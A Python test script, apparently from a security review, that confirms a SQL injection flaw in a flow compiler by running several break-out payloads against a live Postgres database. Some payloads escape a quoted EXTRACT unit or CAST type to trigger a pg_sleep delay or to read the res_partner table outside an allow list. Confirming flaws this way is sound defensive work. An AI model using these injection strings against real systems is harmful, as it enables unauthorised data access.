"""Live-PG test of the quoted-operand injection, several payloads, via the real gateway.
A control run (benign expr) gives the baseline time; a pg_sleep payload that runs shows a
delay; a res_partner subquery that runs shows the allow list bypassed to read another table."""
import asyncio, copy, time, datetime, yaml
from truejoin.adapters.outbound.flows.flow_files import read_flow
from truejoin.adapters.outbound.sqlglot_flow import SqlglotFlowCompiler
from truejoin.ports.flow_sql import FlowSqlError
from truejoin.bootstrap import load_settings
from truejoin.adapters.outbound.db.factory import DatabaseFactory

BASE = yaml.safe_load(open("/home/claude/truejoin/tests/flows/fixtures/tedarik/flows/supply-chain.yaml"))

# counts columns must be bare (no alias). The injection point is a quoted operand that
# sqlglot renders raw. EXTRACT unit and an unknown CAST type both reach it.
CASES = {
  "control":        "state <> 'cancel'",
  # EXTRACT unit: break out, add a pg_sleep subquery, come back in.
  "extract-sleep":  'EXTRACT("epoch FROM date_order) >= 0 OR (SELECT COUNT(*) FROM pg_sleep(3)) > -1 OR EXTRACT(epoch FROM date_order" FROM date_order) >= 0',
  # EXTRACT unit: read a table the flow does not read.
  "extract-read":   'EXTRACT("epoch FROM date_order) >= 0 AND (SELECT COUNT(*) FROM res_partner) >= 0 OR EXTRACT(epoch FROM date_order" FROM date_order) >= 0',
  # Unknown CAST type carrying the break-out.
  "cast-type":      'CAST(id AS "bigint) >= 0 OR (SELECT COUNT(*) FROM res_partner) >= 0 OR CAST(id AS bigint")',
}

async def main():
    settings = load_settings("/tmp/security-a1/config.yaml")
    gw = DatabaseFactory().create(settings.database("tedarik"))
    await gw.connect()
    try:
        for label, expr in CASES.items():
            raw = copy.deepcopy(BASE)
            raw["objects"]["order"]["counts"] = [{"expr": expr, "evidence": "human"}]
            try:
                flow = read_flow(yaml.safe_dump(raw))
                q = SqlglotFlowCompiler().compile(flow).query("counted")
            except (FlowSqlError, Exception) as e:
                print(f"[{label}] compile refused: {type(e).__name__}: {str(e)[:120]}"); continue
            frag = " ".join(q.sql.split())
            where = frag[frag.find("WHERE"):frag.find("UNION")][:160]
            try:
                t0 = time.time()
                rows = await gw.execute_query(q.sql, q.bind({"at": datetime.datetime(2027,1,1)}))
                dt = time.time() - t0
                print(f"[{label}] RAN {dt:5.2f}s rows={list(rows)[:1]}  | {where}")
            except Exception as e:
                print(f"[{label}] exec error {type(e).__name__}: {str(e)[:140]}")
    finally:
        await gw.disconnect()

asyncio.run(main())
